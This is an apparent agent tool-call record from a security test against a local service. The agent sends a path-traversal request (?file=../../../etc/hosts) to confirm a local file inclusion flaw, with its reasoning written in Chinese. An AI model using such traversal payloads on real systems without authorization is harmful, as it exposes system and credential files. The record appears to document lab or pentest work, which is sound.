# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 发送带路径穿越的 HTTP 请求验证 LFI 漏洞。

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s timeout, expect 200 OK with etc/hosts content","directly_call_identifier":"test_path_traversal_via_file_param","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","url":"http://127.0.0.1:32786/?file=../../../etc/hosts"},"human_readable_thought":"发送带路径穿越的 HTTP 请求验证 LFI 漏洞。","identifier":"probe_lfi_file_param","next_movements":[],"server_name":""}
```

